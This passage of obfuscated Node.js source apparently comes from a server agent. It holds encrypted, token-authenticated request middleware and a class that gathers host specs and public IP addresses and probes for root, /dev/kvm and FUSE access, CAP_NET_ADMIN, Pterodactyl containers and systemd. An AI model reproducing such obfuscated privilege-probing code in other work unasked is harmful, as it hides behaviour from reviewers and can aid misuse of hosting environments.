            'QXhMs': 'WWW-Authenticate',
            'eWPuL': fw(0xaf6),
            'HmLnc': fw(0xce2),
            'Udtfi': fw(0x5ca),
            'wxZPT': fw(0x957),
            'QkHxp': fw(0x1135),
            'xRpkD': function (d) {
                return d();
            },
            'MyTqT': 'HEAD',
            'VLjFh': function (d) {
                return d();
            },
            'SUxcq': '/api/status',
            'JXYWR': 'x-nonce',
            'lQIpz': fw(0x965),
            'kPkHK': 'x-timestamp',
            'dQBzh': fw(0x108a),
            'PNAsi': 'X-Auth-Token',
            'cYvXn': function (d) {
                return d();
            },
            'eQMKr': fw(0xc8f),
            'GgyYR': function (d, f) {
                return d !== f;
            },
            'LnBlP': fw(0xa0f),
            'YGOCf': function (d, f) {
                return d === f;
            },
            'dcMWu': function (d, f) {
                return d > f;
            },
            'OuBjf': 'sha256',
            'NXjnE': fw(0xc41),
            'WGhEE': fw(0x68e),
            'diqVp': function (d, f) {
                return d === f;
            },
            'XWZUh': 'x-aes-encrypted',
            'MTYfE': fw(0xc2f),
            'iaUVZ': fw(0x700),
            'STYMA': function (d) {
                return d();
            }
        };
    return async (d, f, g) => {
        const fx = fw, h = {
                'XrqGj': '/api/proxy/',
                'IKZQs': function (o, p) {
                    return c['XSvgY'](o, p);
                },
                'lAuvD': c[fx(0x3ce)],
                'ZNrka': c[fx(0x6c0)],
                'DmNxk': c[fx(0x2e7)],
                'xNaiB': c[fx(0xbac)],
                'gDDhs': c[fx(0x47b)],
                'EFTjs': fx(0x5ca),
                'HldkR': function (o, p) {
                    return o === p;
                },
                'ZpUqM': c[fx(0x494)],
                'VfyFN': c[fx(0x913)],
                'vkzWO': c['jhOSr'],
                'HGiOn': c['mXjKs'],
                'VUnbX': c[fx(0xccc)],
                'DwXPJ': c[fx(0x11a1)]
            };
        if (d[fx(0xd60)][fx(0x1071)](c[fx(0xea7)]))
            return c[fx(0x799)](g);
        if (c[fx(0xa19)](d['path'], c[fx(0x649)]) || c[fx(0x118e)](d[fx(0xd60)], c[fx(0xd76)])) {
            if (c[fx(0xa82)](d[fx(0xbf0)], c[fx(0x10b8)]))
                return c['qKKjp'](g);
            if (c['GFHnH'](d[fx(0xbf0)], c['UXHzI']))
                return f[fx(0xaca)](c[fx(0xe45)], c[fx(0xd91)]), f[fx(0xe84)](0x195)[fx(0xcaa)]({ 'error': c['BlPID'] });
            const o = d[fx(0x8d)][c[fx(0x79d)]] || d[fx(0x8d)][c[fx(0xbde)]] || '', p = /^Bearer\s+(\S+)$/i[fx(0xa38)](c['whOti'](String, o)), q = p ? p[0x1] : '';
            if (!b || !b[fx(0xff6)](q))
                return f[fx(0xaca)](c[fx(0xb6b)], c[fx(0x824)]), f['status'](0x191)[fx(0xcaa)]({ 'error': c[fx(0x9cd)] });
            return d['is_authenticated'] = !![], d[fx(0xdbb)] = c[fx(0x361)], d[fx(0x2a9)] = !![], c[fx(0x501)](g);
        }
        if (d[fx(0xd60)][fx(0x1071)](c[fx(0x413)]) && !d[fx(0xd60)]['startsWith'](c['wxZPT']) || d[fx(0xd60)][fx(0x1071)](c['QkHxp']))
            return c[fx(0x2c5)](g);
        const i = f[fx(0x6a5)];
        f[fx(0x6a5)] = function (r) {
            const fy = fx;
            if (d['path'][fy(0x1071)](h[fy(0xfb0)]))
                return i['call'](this, r);
            if (a0aH[fy(0xe12)]) {
                const s = h[fy(0x271)](typeof r, fy(0x810)) ? r : Buffer[fy(0x4ae)](r) ? r : JSON[fy(0xe5f)](r);
                return f[fy(0xaca)](fy(0x1d6), h[fy(0x69a)]), f[fy(0xaca)](h[fy(0x4c2)], Buffer['byteLength'](s)[fy(0x1165)]()), i[fy(0x392)](this, s);
            }
            if (f['get'](h[fy(0x8de)]) && f['get'](h[fy(0x8de)])['includes']('application/json'))
                try {
                    if (d[fy(0x9e7)]) {
                        let t;
                        if (d[fy(0xd60)] === h['xNaiB']) {
                            const u = typeof r === h[fy(0x7f6)] ? JSON[fy(0x29e)](r) : r;
                            let v = null;
                            d['key_source'] === h[fy(0x93b)] && b && (v = b['getActiveEciesPub']());
                            const w = a['encryptResponse'](u, v);
                            t = h[fy(0x351)](typeof w, h[fy(0x7f6)]) ? w : JSON[fy(0xe5f)](w);
                        } else {
                            const x = Buffer[fy(0x4ae)](r) ? r : h[fy(0x271)](typeof r, h[fy(0x7f6)]) ? Buffer[fy(0x877)](r, h['ZpUqM']) : Buffer[fy(0x877)](JSON[fy(0xe5f)](r), fy(0xe27));
                            t = a[fy(0xdb9)](x, Buffer[fy(0x877)](a0aH[fy(0xd86)], h[fy(0x4e1)]));
                        }
                        return f[fy(0xaca)](h[fy(0x101a)], h[fy(0x2b8)]), f[fy(0xaca)](h[fy(0x6ed)], a0aH[fy(0x78a)]), f['set'](h[fy(0x4c2)], Buffer[fy(0xcc5)](t, 'utf8')['toString']()), i[fy(0x392)](this, t);
                    } else {
                        const y = h[fy(0x351)](typeof r, fy(0x810)) ? r : JSON[fy(0xe5f)](r);
                        return f[fy(0xaca)](h['ZNrka'], Buffer[fy(0xcc5)](y, h['ZpUqM'])[fy(0x1165)]()), i[fy(0x392)](this, y);
                    }
                } catch (z) {
                    if (!f[fy(0x79c)]) {
                        const A = JSON[fy(0xe5f)]({ 'error': fy(0x5f6)[fy(0x10da)](z[fy(0x163)]) });
                        return f['status'](0x1f4), f['set'](h[fy(0x8de)], h[fy(0x661)]), f[fy(0xaca)](h[fy(0x4c2)], Buffer[fy(0xcc5)](A, fy(0xe27))[fy(0x1165)]()), i[fy(0x392)](this, A);
                    }
                    throw z;
                }
            return i[fy(0x392)](this, r);
        };
        const j = f[fx(0x199)];
        f[fx(0x199)] = function (...r) {
            const fz = fx;
            return a0aH[fz(0xe12)] && !d['path']['startsWith'](c['XJjdH']) && !f[fz(0x951)](fz(0x1d6)) && f[fz(0xaca)](c['jhOSr'], c['wCkTr']), j[fz(0xad8)](this, r);
        };
        if (c[fx(0xa19)](d[fx(0xbf0)], c[fx(0x10b8)]) || d[fx(0xbf0)] === c['MyTqT'])
            return a0aH[fx(0xe12)] && f[fx(0xaca)](c['jhOSr'], c[fx(0x3ce)]), c[fx(0x5ea)](g);
        d[fx(0x9e7)] = ![];
        const k = [
            fx(0xd22),
            c['SUxcq']
        ];
        if (a0aH[fx(0xe12)])
            return d[fx(0x9e7)] = !![], c[fx(0x501)](g);
        const l = d[fx(0x8d)][c[fx(0x4d6)]] || d[fx(0x8d)][c[fx(0xe59)]], m = d['headers'][c['kPkHK']] || d['headers'][c[fx(0x701)]], n = d['headers'][fx(0x39a)] || d['headers'][c[fx(0x5ab)]];
        if (!l || !m || !n)
            return k[fx(0xc15)](d[fx(0xd60)]) ? c[fx(0x114e)](g) : f[fx(0xe84)](0x191)['json']({ 'error': c[fx(0xf32)] });
        try {
            let r = Buffer['alloc'](0x0);
            if (c[fx(0x1126)](d[fx(0xd60)], c[fx(0xe03)]) && !(d[fx(0xd60)][fx(0x1071)](c['XJjdH']) && d['path'] !== '/api/proxy/config')) {
                if (Buffer[fx(0x4ae)](d['body']))
                    r = d[fx(0xcf6)];
                else {
                    if (c['YGOCf'](typeof d['body'], c['anItx']))
                        r = Buffer[fx(0x877)](d['body'], 'utf-8');
                }
            }
            const s = c[fx(0xd2d)](r[fx(0x77b)], 0x0) ? a0k[fx(0xf3)](c['OuBjf'])[fx(0xb10)](r)[fx(0xf11)](c[fx(0x5a9)]) : '', t = b ? b['getActiveEcdsaVk']() : null, u = a[fx(0x1117)](d[fx(0xbf0)], d[fx(0xd60)], s, l, m, n, t);
            d[fx(0x9e7)] = !![], d[fx(0xdbb)] = c[fx(0x6b1)](u, fx(0x5ca)) ? c[fx(0x361)] : c['WGhEE'];
        } catch (v) {
            return k[fx(0xc15)](d[fx(0xd60)]) ? g() : f['status'](0x191)['json']({ 'error': fx(0x99a)[fx(0x10da)](v[fx(0x163)]) });
        }
        if (d[fx(0xcf6)] && c['YGOCf'](typeof d[fx(0xcf6)], c[fx(0x47b)])) {
            const w = c[fx(0x13e)]((d['headers'][c[fx(0xa9b)]] || '')['toLowerCase'](), c[fx(0x1b4)]);
            try {
                if (w && d[fx(0x9e7)]) {
                    const x = Buffer[fx(0x877)](a0aH['SESSION_KEY'], fx(0xc23)), y = a[fx(0xdc1)](d[fx(0xcf6)], x);
                    d[fx(0xcf6)] = JSON[fx(0x29e)](y);
                } else {
                    if (d[fx(0xcf6)][fx(0x1071)](c[fx(0xecd)])) {
                        const z = Buffer[fx(0x877)](d['body'], c['JeSFF'])[fx(0x1165)](c[fx(0x8ac)]);
                        d[fx(0xcf6)] = JSON[fx(0x29e)](z);
                    } else {
                        if (d['body'][fx(0xa4d)]()[fx(0x1071)]('{') || d[fx(0xcf6)][fx(0xa4d)]()[fx(0x1071)]('['))
                            d[fx(0xcf6)] = JSON[fx(0x29e)](d['body']);
                        else {
                            if (c[fx(0x6b1)](d['body'][fx(0xa4d)](), ''))
                                d[fx(0xcf6)] = {};
                        }
                    }
                }
            } catch (A) {
                return a0S[fx(0x384)](fx(0xc56)['concat'](A[fx(0x163)])), f[fx(0xe84)](0x190)[fx(0xcaa)]({ 'error': fx(0x10ac)[fx(0x10da)](A['message']) });
            }
        }
        c[fx(0x5ad)](g);
    };
}
class a0aS {
    constructor() {
        const fA = a0dc;
        this['lastNetworkStats'] = {
            'rx': 0x0,
            'tx': 0x0
        }, this[fA(0xbae)] = 0x0, this[fA(0xe23)] = 0x0, this[fA(0xb38)] = Date[fA(0x50d)]() / 0x3e8;
    }
    async [a0dc(0xe4e)]() {
        const fB = a0dc, a = {
                'NNcyq': fB(0x3c0),
                'ZIIYO': fB(0xe27),
                'hsARs': fB(0xab7),
                'PSmDK': function (d, f, g) {
                    return d(f, g);
                },
                'qOyLt': fB(0x55b),
                'tXVmX': fB(0x9c4),
                'oPNfq': function (d, f) {
                    return d > f;
                },
                'DCKqo': function (d, f) {
                    return d === f;
                },
                'xvKHM': function (d, f) {
                    return d(f);
                },
                'BNOGx': function (d, f) {
                    return d - f;
                }
            };
        let b = null, c = null;
        try {
            const d = (await a0m['readFile'](a[fB(0x270)], a[fB(0x93e)]))[fB(0xa4d)]();
            b = d === a[fB(0xb6)] ? null : parseInt(d, 0xa), c = a[fB(0xfa3)](parseInt, (await a0m[fB(0xb8c)](a[fB(0x418)], a[fB(0x93e)]))[fB(0xa4d)](), 0xa);
        } catch {
            try {
                b = parseInt((await a0m[fB(0xb8c)](a[fB(0x5c8)], a[fB(0x93e)]))[fB(0xa4d)](), 0xa), c = a['PSmDK'](parseInt, (await a0m[fB(0xb8c)]('/sys/fs/cgroup/memory/memory.usage_in_bytes', a[fB(0x93e)]))[fB(0xa4d)](), 0xa);
                if (a[fB(0x946)](b, 0x7ffffffffffff000))
                    b = null;
            } catch {
                const f = await a0u[fB(0x233)]();
                b = f[fB(0xd0b)], c = f[fB(0xa06)];
            }
        }
        if (a['DCKqo'](b, null)) {
            const g = await a0u['mem']();
            b = g[fB(0xd0b)], (c === null || a[fB(0x802)](isNaN, c)) && (c = g[fB(0xa06)]);
        }
        return {
            'total': b,
            'used': c,
            'available': b - c,
            'free': a[fB(0xb82)](b, c),
            'cached': 0x0,
            'buffers': 0x0
        };
    }
    async [a0dc(0x446)]() {
        const fC = a0dc, a = await this[fC(0xd39)](), b = await this['collectLocalInfo'](a['virtualization']), c = await this[fC(0xd8c)](), d = a0aS[fC(0x352)](a, b, c);
        return a0S['debug'](fC(0xe34)[fC(0x10da)](JSON[fC(0xe5f)](d, null, 0x2)), 0x1), d;
    }
    static [a0dc(0x352)](a, b, c) {
        const fD = a0dc;
        return {
            'arch': a[fD(0x11a7)],
            'cpu_cores': a[fD(0x8e8)],
            'cpu_name': a[fD(0xe18)],
            'disk_total': b[fD(0x745)],
            'gpu_name': a[fD(0x192)],
            'ipv4': c['ipv4'] ?? null,
            'ipv6': c['ipv6'] ?? null,
            'mem_total': b[fD(0xf98)],
            'os': a['os'],
            'kernel_version': a[fD(0x1150)],
            'swap_total': b[fD(0x4b1)],
            'version': a[fD(0x315)],
            'virtualization': a[fD(0x7f)],
            'marks': Array['isArray'](a['marks']) ? [...a[fD(0x399)]] : []
        };
    }
    static [a0dc(0xcb6)]() {
        const fE = a0dc;
        return {
            'arch': '',
            'cpu_cores': 0x0,
            'cpu_name': '',
            'gpu_name': '',
            'os': '',
            'kernel_version': '',
            'version': a0aH[fE(0x78a)],
            'virtualization': '',
            'marks': []
        };
    }
    static ['localFallback']() {
        return {
            'disk_total': 0x0,
            'mem_total': 0x0,
            'swap_total': 0x0
        };
    }
    static [a0dc(0x578)]() {
        return {
            'ipv4': null,
            'ipv6': null
        };
    }
    async [a0dc(0xd39)]() {
        const fF = a0dc;
        let a = {}, b = {};
        try {
            a = await a0u[fF(0x1111)]();
        } catch (d) {
            a0S[fF(0x16d)](fF(0x11a2)[fF(0x10da)](d[fF(0x163)]), 0x1);
        }
        try {
            b = await a0u[fF(0x1b0)]();
        } catch (f) {
            a0S['debug'](fF(0x9c9)[fF(0x10da)](f[fF(0x163)]), 0x1);
        }
        let c = '';
        try {
            c = await this[fF(0x41a)]();
        } catch (g) {
            a0S[fF(0x16d)](fF(0x100)[fF(0x10da)](g[fF(0x163)]), 0x1);
        }
        return {
            'arch': a0p[fF(0x11a7)]() || '',
            'cpu_cores': a[fF(0x25b)] || 0x0,
            'cpu_name': a[fF(0xed5)] || '',
            'gpu_name': '',
            'os': ''[fF(0x10da)](b[fF(0x117e)] || '', '\x20')[fF(0x10da)](b['release'] || '')[fF(0xa4d)](),
            'kernel_version': b['kernel'] || '',
            'version': a0aH[fF(0x78a)],
            'virtualization': c,
            'marks': this[fF(0xc79)]()
        };
    }
    async [a0dc(0xce6)](a) {
        const fG = a0dc;
        let b = 0x0;
        try {
            b = (await a0u[fG(0x2bd)]())[0x0]?.[fG(0x435)] || 0x0;
        } catch (d) {
            a0S[fG(0x16d)](fG(0x10a1)['concat'](d[fG(0x163)]), 0x1);
        }
        let c = {
            'total': 0x0,
            'swaptotal': 0x0
        };
        try {
            c = await this['getContainerMemory']() || c;
        } catch (f) {
            a0S[fG(0x16d)](fG(0x11aa)[fG(0x10da)](f[fG(0x163)]), 0x1);
        }
        return {
            'disk_total': b,
            'mem_total': c[fG(0xd0b)] || 0x0,
            'swap_total': c[fG(0xf13)] || 0x0
        };
    }
    async [a0dc(0xd8c)]() {
        const fH = a0dc, a = {
                'QvlIx': function (d, f) {
                    return d === f;
                },
                'PDcha': fH(0x9c1),
                'eeQcl': function (d, f) {
                    return d === f;
                },
                'lwYkQ': function (d, f) {
                    return d === f;
                },
                'fCxJO': 'fulfilled',
                'lGpfE': function (d, f) {
                    return d === f;
                }
            }, [b, c] = await Promise[fH(0x99f)]([
                this[fH(0x103b)](),
                this[fH(0x6d7)]()
            ]);
        if (a[fH(0x752)](b[fH(0xe84)], a[fH(0x483)]))
            a0S[fH(0x16d)](fH(0x100c)[fH(0x10da)](b[fH(0x593)]), 0x1);
        if (a[fH(0xdc8)](c[fH(0xe84)], fH(0x9c1)))
            a0S[fH(0x16d)]('获取\x20IPv6\x20失败:\x20'['concat'](c[fH(0x593)]), 0x1);
        return {
            'ipv4': a[fH(0x90d)](b['status'], a[fH(0x1091)]) ? b[fH(0x1167)] : null,
            'ipv6': a[fH(0xee9)](c[fH(0xe84)], a[fH(0x1091)]) ? c[fH(0x1167)] : null
        };
    }
    static [a0dc(0x5d6)] = a0dc(0xf3a);
    static [a0dc(0x4c8)] = '/dev';
    static ['MARKS_ETC_ROOT'] = a0dc(0xdc4);
    static [a0dc(0xbfc)] = a0dc(0xa36);
    static [a0dc(0xc9e)] = '/';
    [a0dc(0xc79)]() {
        const fI = a0dc, a = {
                'cTodh': function (d, f) {
                    return d === f;
                },
                'LPgbd': 'linux',
                'dFZHH': 'root',
                'jJzaY': fI(0x489),
                'iVSij': fI(0xb3c),
                'bHKCN': fI(0x10d7),
                'hlGMc': function (d) {
                    return d();
                },
                'XAweJ': fI(0xcfd),
                'nLhwb': 'kmode1',
                'kWvWT': 'kmode2',
                'HMwMD': fI(0x71c),
                'kKwLg': fI(0x74b)
            }, b = [];
        if (a[fI(0xc96)](process['platform'], a[fI(0x104b)])) {
            const d = [
                [
                    a[fI(0x924)],
                    () => this['_markRoot']()
                ],
                [
                    a[fI(0xfe4)],
                    () => this['_markKvm']()
                ],
                [
                    fI(0x7a5),
                    () => this[fI(0x247)]()
                ],
                [
                    fI(0x1047),
                    () => this[fI(0x387)]()
                ],
                [
                    a[fI(0x3b0)],
                    () => this[fI(0x85e)]()
                ],
                [
                    a[fI(0xa55)],
                    () => this[fI(0xcf5)]()
                ]
            ];
            for (const [f, g] of d) {
                try {
                    if (a[fI(0x79a)](g))
                        b[fI(0x685)](f);
                } catch (h) {
                    a0S[fI(0x16d)](fI(0x87e)[fI(0x10da)](f, fI(0x1054))[fI(0x10da)](h[fI(0x163)]), 0x1);
                }
            }
        }
        const c = [
            [
                a[fI(0xa4b)],
                () => this[fI(0x89f)]()
            ],
            [
                a['nLhwb'],
                () => this[fI(0x26f)]()
            ],
            [
                a[fI(0x1020)],
                () => this[fI(0x1c4)]()
            ],
            [
                a[fI(0x8f)],
                () => this['_markKmode3']()
            ]
        ];
        for (const [i, j] of c) {
            try {
                if (j())
                    b[fI(0x685)](i);
            } catch (k) {
                a0S['debug'](fI(0x87e)[fI(0x10da)](i, ']:\x20')['concat'](k['message']), 0x1);
            }
        }
        return a0S[fI(0x16d)](fI(0x16a)['concat'](b['join'](',') || a[fI(0x56c)]), 0x1), b;
    }
    [a0dc(0x89f)]() {
        const fJ = a0dc, a = {
                'TFteO': function (b, c) {
                    return b === c;
                }
            };
        return a[fJ(0x1158)](a0aZ[fJ(0x25c)][fJ(0x98)], !![]);
    }
    ['_markKmode1']() {
        const fK = a0dc;
        return a0aH[fK(0x4d9)] === '1';
    }
    ['_markKmode2']() {
        const fL = a0dc, a = {
                'xmxAw': function (b, c) {
                    return b === c;
                }
            };
        return a[fL(0x2a1)](a0aH['KMODE'], '2');
    }
    [a0dc(0x15b)]() {
        const fM = a0dc, a = {
                'uPtEc': function (b, c) {
                    return b === c;
                }
            };
        return a[fM(0x663)](a0aH[fM(0x4d9)], '3');
    }
    [a0dc(0x922)]() {
        const fN = a0dc, a = {
                'spSbb': function (b, c) {
                    return b !== c;
                },
                'NuZLe': fN(0x9a1),
                'VowYE': function (b, c) {
                    return b !== c;
                },
                'gpKLu': function (b, c) {
                    return b === c;
                }
            };
        if (a[fN(0x45e)](typeof process[fN(0x398)], a['NuZLe']) || a[fN(0xad1)](typeof process[fN(0x77f)], fN(0x9a1)))
            return ![];
        return process[fN(0x398)]() === 0x0 && a['gpKLu'](process[fN(0x77f)](), 0x0);
    }
    ['_markKvm']() {
        const fO = a0dc, a = { 'ZdYRY': fO(0x489) };
        return a0aS['_charDeviceRW'](a0o[fO(0x801)](a0aS[fO(0x4c8)], a[fO(0xd77)]), 0xa, 0xe8);
    }
    ['_markFuse']() {
        const fP = a0dc, a = {
                'cvuPH': 'fuse',
                'xMufY': 'bin/fusermount3',
                'bxOvm': fP(0x1bc),
                'gdhbL': fP(0x62f),
                'dgQlv': function (b, c) {
                    return b & c;
                },
                'ayfyi': function (b, c) {
                    return b & c;
                }
            };
        if (!a0aS['_charDeviceRW'](a0o[fP(0x801)](a0aS[fP(0x4c8)], a['cvuPH']), 0xa, 0xe5))
            return ![];
        if (this[fP(0xfce)](0x15))
            return !![];
        for (const b of [
                fP(0x1066),
                a['xMufY'],
                a[fP(0x2b0)],
                a[fP(0x57e)]
            ]) {
            try {
                const c = a0l[fP(0x208)](a0o['join'](a0aS[fP(0xc9e)], b));
                if (c[fP(0x4af)]() && a['dgQlv'](c[fP(0x415)], 0x800) && a[fP(0x114f)](c[fP(0x415)], 0x49))
                    return !![];
            } catch {
            }
        }
        return ![];
    }
    ['_markNetadmin']() {
        const fQ = a0dc;
        return this[fQ(0xfce)](0xc);
    }
    [a0dc(0x247)]() {
        const fR = a0dc, a = {
                'XtlbC': fR(0x7f8),
                'EbIdn': fR(0x934),
                'rWSRi': fR(0xe37),
                'YFDGh': fR(0xe27),
                'XdLIX': fR(0x10c1),
                'SHJIB': fR(0xa11),
                'tTXsK': fR(0x7b8),
                'jEefB': fR(0x10ff)
            };
        if (a0aS[fR(0x313)](a0o[fR(0x801)](a0aS[fR(0x5d6)], a[fR(0x37e)], fR(0xd7c)), Buffer[fR(0x877)]('/var/lib/pterodactyl/')))
            return !![];
        for (const g of [
                fR(0x7f8),
                '1'
            ]) {
            const h = a0aS[fR(0x105)](a0o[fR(0x801)](a0aS[fR(0x5d6)], g, a[fR(0xc5b)]));
            if (!h)
                continue;
            const i = h['toString']('utf8')[fR(0x136)]('\x00'), j = i['some'](l => l[fR(0x1071)](fR(0x168))), k = i[fR(0xc84)](l => l[fR(0x1071)](fR(0xa8)));
            if (j && k)
                return !![];
        }
        const b = a0aS[fR(0x105)](a0o[fR(0x801)](a0aS[fR(0x309)], a[fR(0xe7e)]));
        if (!b)
            return ![];
        const c = b[fR(0x1165)](a[fR(0x847)])[fR(0xa4d)]()[fR(0x9f4)]();
        if (!/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/['test'](c))
            return ![];
        try {
            if (!a0l['statSync'](a0o['join'](a0aS[fR(0xc9e)], a[fR(0xc06)], a[fR(0x17b)]))['isDirectory']())
                return ![];
        } catch {
            return ![];
        }
        if (typeof process[fR(0x398)] !== fR(0x9a1))
            return ![];
        const d = process['geteuid'](), f = a0aS[fR(0x105)](a0o['join'](a0aS[fR(0x309)], a['tTXsK']));
        if (!f)
            return ![];
        for (const l of f[fR(0x1165)](a[fR(0x847)])['split']('\x0a')) {
            const m = l['split'](':');
            if (m['length'] > 0x2 && Number(m[0x2]) === d)
                return ![];
        }
        return a0l[fR(0xe5d)](a0o[fR(0x801)](a0aS[fR(0xc9e)], a[fR(0x1ee)])) || a0l[fR(0xe5d)](a0o['join'](a0aS['MARKS_RUN_ROOT'], fR(0xcdf)));
    }
    [a0dc(0x387)]() {
        const fS = a0dc, a = {
                'zyBLe': 'systemd',
                'VULed': fS(0x91c),
                'BRlns': fS(0x1051),
                'eypYw': fS(0xb84),
                'kgRfl': fS(0x108)
            };
        try {
            if (!a0l['statSync'](a0o[fS(0x801)](a0aS['MARKS_RUN_ROOT'], 'systemd', fS(0xd1d)))[fS(0x9fe)]())
                return ![];
        } catch {
            return ![];
        }
        if (!a0l[fS(0xe5d)](a0o[fS(0x801)](a0aS[fS(0xbfc)], a[fS(0xd9f)], a['VULed'])) && !a0l[fS(0xe5d)](a0o[fS(0x801)](a0aS[fS(0xbfc)], a[fS(0x10f8)], a[fS(0xb3)])))
            return ![];
        if (!a0aS['_systemctlLocatable']())
            return ![];
        const b = a0aS[fS(0x105)](a0o[fS(0x801)](a0aS[fS(0x5d6)], '1', 'comm'));
        if (b) {
            const c = b['toString'](fS(0xe27))[fS(0xa4d)]();
            if (c)
                return c[fS(0x9f4)]()[fS(0xc15)](a[fS(0xd9f)]);
        }
        try {
            const d = a0l[fS(0x512)](a0o[fS(0x801)](a0aS['MARKS_PROC_ROOT'], '1', a['kgRfl']));
            if (d && !a0o[fS(0x198)](d)[fS(0x9f4)]()[fS(0xc15)](a[fS(0xd9f)]))
                return ![];
        } catch {
        }
        return !![];
    }
    [a0dc(0xfce)](a) {
        const fT = a0dc, b = {
                'ORkMY': fT(0x7f8),
                'hRjme': fT(0xe84),
                'xYkYu': 'utf8',
                'rBnba': function (d, f) {
                    return d < f;
                },
                'AGuhQ': function (d, f) {
                    return d === f;
                },
                'ZAVgF': function (d, f) {
                    return d & f;
                },
                'LtQrg': function (d, f) {
                    return d(f);
                },
                'Rvsfe': function (d, f) {
                    return d + f;
                },
                'tvsqx': function (d, f) {
                    return d(f);
                }
            }, c = a0aS[fT(0x105)](a0o[fT(0x801)](a0aS[fT(0x5d6)], b[fT(0x8b3)], b[fT(0xdce)]));
        if (!c)
            return ![];
        for (const d of c[fT(0x1165)](b[fT(0xe06)])['split']('\x0a')) {
            if (d['startsWith'](fT(0x9eb))) {
                const f = d[fT(0x136)](/\s+/);
                if (b['rBnba'](f['length'], 0x2))
                    return ![];
                try {
                    return b[fT(0xddd)](b[fT(0x2ee)](b['LtQrg'](BigInt, b[fT(0x9f9)]('0x', f[0x1])) >> b[fT(0xd5b)](BigInt, a), 0x1n), 0x1n);
                } catch {
                    return ![];
                }
            }
        }
        return ![];
    }
    static [a0dc(0xb7b)]() {
        const fU = a0dc, a = {
                'bYveG': fU(0x64d),
                'QQcua': fU(0xfe3),
                'WSgjP': fU(0x9a3)
            };
        for (const b of [
                fU(0x921),
                a[fU(0xf73)],
                a['QQcua']
            ]) {
            if (a0aS[fU(0xab)](a0o[fU(0x801)](a0aS[fU(0xc9e)], b)))
                return !![];
        }
        for (const c of (process.env.PATH || '')[fU(0x136)](a0o[fU(0x67a)])) {
            if (c && a0aS[fU(0xab)](a0o[fU(0x801)](c, a[fU(0xe3d)])))
                return !![];
        }
        return ![];
    }
    static [a0dc(0xab)](a) {
        const fV = a0dc, b = {
                'OASzc': function (c, d) {
                    return c & d;
                }
            };
        try {
            const c = a0l['statSync'](a);
            return c['isFile']() && b[fV(0x27a)](c['mode'], 0x49) !== 0x0;
        } catch {
            return ![];
        }
    }
    static ['_charDeviceRW'](a, b, c) {
        const fW = a0dc, d = {
                'GRMMk': function (f, g) {
                    return f !== g;
                }
            };
        try {
            const f = a0l['statSync'](a);
            if (!f[fW(0xa3)]())
                return ![];
            if (d[fW(0x1179)](a0aS['_devMajor'](f['rdev']), b) || a0aS[fW(0x9e6)](f[fW(0x11f)]) !== c)
                return ![];
            const g = a0l[fW(0x10b)](a, 'r+');
            try {
                return !![];
            } finally {
                a0l[fW(0xc2)](g);
            }
        } catch {
            return ![];
        }
    }
    static ['_devMajor'](a) {
        const fX = a0dc, b = {
                'ybrPk': function (f, g) {
                    return f % g;
                },
                'BIXtA': function (f, g) {
                    return f / g;
                },
                'phNHy': function (f, g) {
                    return f | g;
                },
                'HbrQm': function (f, g) {
                    return f & g;
                }
            }, c = b[fX(0x31d)](Math['floor'](b[fX(0xc54)](a, 0x100)), 0x1000), d = Math[fX(0xf06)](a / 0x100000000);
        return b['phNHy'](c, b[fX(0xac2)](d, ~0xfff)) >>> 0x0;
    }
    static [a0dc(0x9e6)](a) {
        const fY = a0dc, b = {
                'wZTPh': function (f, g) {
                    return f % g;
                },
                'lHmcn': function (f, g) {
                    return f & g;
                },
                'DKMpU': function (f, g) {
                    return f >>> g;
                }
            }, c = b[fY(0x165)](a, 0x100), d = b[fY(0x107)](b['wZTPh'](Math['floor'](a / 0x1000), 0x100000), 0xfff00);
        return b[fY(0xe74)](c | d, 0x0);
    }
    static [a0dc(0x105)](a, b = 0x400 * 0x400) {
        const fZ = a0dc, c = {
                'qeuxO': function (f, g) {
                    return f - g;
                },
                'xZslN': function (f, g) {
                    return f !== g;
                }
            };
        let d = null;
        try {
            d = a0l[fZ(0x10b)](a, 'r');
            const f = Buffer[fZ(0xd72)](0x2000), g = [];
            let h = 0x0;
            while (h < b) {
                const i = a0l[fZ(0x1077)](d, f, 0x0, Math[fZ(0x640)](f[fZ(0x77b)], c[fZ(0xafa)](b, h)), null);
                if (!i)
                    break;
                g[fZ(0x685)](Buffer[fZ(0x877)](f[fZ(0x1b8)](0x0, i))), h += i;
            }
            return Buffer[fZ(0x10da)](g);
        } catch {
            return null;
        } finally {
            if (c[fZ(0x10b7)](d, null))
                try {
                    a0l[fZ(0xc2)](d);
                } catch {
                }
        }
    }
    static ['_fileContains'](a, b, c = 0x400 * 0x400, d = 0x2000) {
        const g0 = a0dc, f = {
                'qKzOb': function (h, i) {
                    return h - i;
                },
                'cYLDv': function (h, i) {
                    return h < i;
                },
                'HlrDz': function (h, i) {
                    return h - i;
                },
                'kqacv': function (h, i) {
                    return h !== i;
                },
                'eDDfP': function (h, i) {
                    return h - i;
                },
                'IlZNm': function (h, i) {
                    return h !== i;
                }
            };
        let g = null;
        try {
            g = a0l['openSync'](a, 'r');
            const h = Math[g0(0xab7)](0x0, f['qKzOb'](b[g0(0x77b)], 0x1)), i = Buffer['alloc'](d);
            let j = Buffer[g0(0xd72)](0x0), k = 0x0;
            while (f[g0(0xb5)](k, c)) {
                const l = a0l[g0(0x1077)](g, i, 0x0, Math[g0(0x640)](d, f[g0(0xbf)](c, k)), null);
                if (!l)
                    break;
                k += l;
                const m = Buffer['concat']([
                    j,
                    i[g0(0x1b8)](0x0, l)
                ]);
                if (f[g0(0x279)](m[g0(0xa15)](b), -0x1))
                    return !![];
                j = h ? Buffer[g0(0x877)](m['subarray'](Math[g0(0xab7)](0x0, f[g0(0x1029)](m[g0(0x77b)], h)))) : Buffer[g0(0xd72)](0x0);
            }
            return ![];
        } catch {
            return ![];
        } finally {
            if (f[g0(0x49d)](g, null))
                try {
                    a0l[g0(0xc2)](g);
                } catch {
                }
        }
    }
    [a0dc(0x808)]() {
        const g1 = a0dc, a = {
                'TWkIt': 'IPv4',
                'LPrvQ': function (c, d) {
                    return c === d;
                }
            }, b = a0p[g1(0xa86)]();
        for (const c of Object[g1(0xbfb)](b)) {
            for (const d of b[c]) {
                const f = d['family'] === a[g1(0xb65)] || a[g1(0xc9c)](d[g1(0xb1f)], 0x4);
                if (f && !d[g1(0xa89)]) {
                    if (!/^10\./[g1(0x367)](d['address']) && !/^192\.168\./[g1(0x367)](d[g1(0x2a2)]) && !/^172\.(1[6-9]|2[0-9]|3[0-1])\./['test'](d[g1(0x2a2)]))
                        return d[g1(0x2a2)];
                }
            }
        }
        return null;
    }
